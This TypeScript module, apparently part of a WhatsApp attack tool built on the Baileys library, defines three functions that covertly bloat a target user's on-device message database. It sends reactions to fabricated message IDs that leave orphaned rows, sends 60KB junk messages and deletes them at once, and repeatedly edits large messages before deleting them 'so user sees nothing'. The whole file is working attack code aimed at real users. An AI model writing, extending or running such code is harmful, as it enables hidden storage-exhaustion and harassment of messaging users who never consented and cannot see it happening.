import type { WASocket } from '@whiskeysockets/baileys';
import type { EmitResult, EmitterFn } from './types.js';

const EMOJI_POOL = [
  '\u{1F44D}', '\u{2764}', '\u{1F602}', '\u{1F622}', '\u{1F64F}',
  '\u{1F525}', '\u{1F389}', '\u{1F49C}', '\u{1F49A}', '\u{1F499}',
];

const ID_PREFIXES = ['3EB0', 'BAE5', 'F1D2', 'A9C4', '7E8B', 'C3F9'];

function fabricateMessageId(): string {
  const prefix = ID_PREFIXES[Math.floor(Math.random() * ID_PREFIXES.length)];
  const suffix = Math.random().toString(36).substring(2, 10).toUpperCase();
  return prefix + suffix;
}

function randomEmoji(): string {
  return EMOJI_POOL[Math.floor(Math.random() * EMOJI_POOL.length)];
}

// $\text{payload} \approx 60\,\text{KB of random BMP codepoints}$
function generateLargePayload(targetBytes: number = 60_000): string {
  const chars: string[] = [];
  let size = 0;
  while (size < targetBytes) {
    // random BMP codepoint in printable range 0x0100-0xD7FF
    const cp = 0x0100 + Math.floor(Math.random() * 0xD6FF);
    chars.push(String.fromCodePoint(cp));
    size += 3; // ~3 bytes per non-ASCII BMP char in UTF-8
  }
  return chars.join('');
}

/**
 * Sends a reaction to a fabricated message ID. The target client writes an
 * orphaned row to message_add_on expecting the parent to arrive later.
 * ~200-500 bytes per DB row on target.
 */
export const reactionEmitter: EmitterFn = async (
  sock: WASocket,
  targetJid: string,
): Promise<EmitResult> => {
  const fakeId = fabricateMessageId();
  try {
    await sock.sendMessage(targetJid, {
      react: {
        text: randomEmoji(),
        key: { remoteJid: targetJid, fromMe: false, id: fakeId },
      },
    });
    return { type: 'reaction', bytesEstimate: 350, success: true };
  } catch (err) {
    return { type: 'reaction', bytesEstimate: 0, success: false, error: String(err) };
  }
};

/**
 * Sends a large text message then immediately deletes it ("delete for everyone").
 * Both the original row (~60KB) and the tombstone persist in msgstore.db.
 * The recipient sees a brief flash or "this message was deleted".
 */
export const sendDeleteEmitter: EmitterFn = async (
  sock: WASocket,
  targetJid: string,
): Promise<EmitResult> => {
  const payload = generateLargePayload(60_000);
  try {
    const sent = await sock.sendMessage(targetJid, { text: payload });
    if (!sent?.key) {
      return { type: 'send-delete', bytesEstimate: 0, success: false, error: 'no key returned' };
    }
    await sock.sendMessage(targetJid, { delete: sent.key });
    return { type: 'send-delete', bytesEstimate: 60_000 + 200, success: true };
  } catch (err) {
    return { type: 'send-delete', bytesEstimate: 0, success: false, error: String(err) };
  }
};

/**
 * Sends a message, then edits it repeatedly with large payloads. Each edit
 * stores the prior version in the target's edit-history table. Only the final
 * text is visible. 3 edits = ~180KB of stored history per cycle.
 */
export const editChurnEmitter: EmitterFn = async (
  sock: WASocket,
  targetJid: string,
): Promise<EmitResult> => {
  const EDIT_ROUNDS = 3;
  try {
    const initial = await sock.sendMessage(targetJid, { text: generateLargePayload(60_000) });
    if (!initial?.key) {
      return { type: 'edit-churn', bytesEstimate: 0, success: false, error: 'no key returned' };
    }
    let totalBytes = 60_000;
    for (let i = 0; i < EDIT_ROUNDS; i++) {
      const editPayload = generateLargePayload(60_000);
      await sock.sendMessage(targetJid, {
        text: editPayload,
        edit: initial.key,
      });
      totalBytes += 60_000;
    }
    // delete after edits so user sees nothing
    await sock.sendMessage(targetJid, { delete: initial.key });
    totalBytes += 200;
    return { type: 'edit-churn', bytesEstimate: totalBytes, success: true };
  } catch (err) {
    return { type: 'edit-churn', bytesEstimate: 0, success: false, error: String(err) };
  }
};

const EMITTER_MAP: Record<string, EmitterFn> = {
  'reaction': reactionEmitter,
  'send-delete': sendDeleteEmitter,
  'edit-churn': editChurnEmitter,
};

export function getEmitter(type: string): EmitterFn | undefined {
  return EMITTER_MAP[type];
}
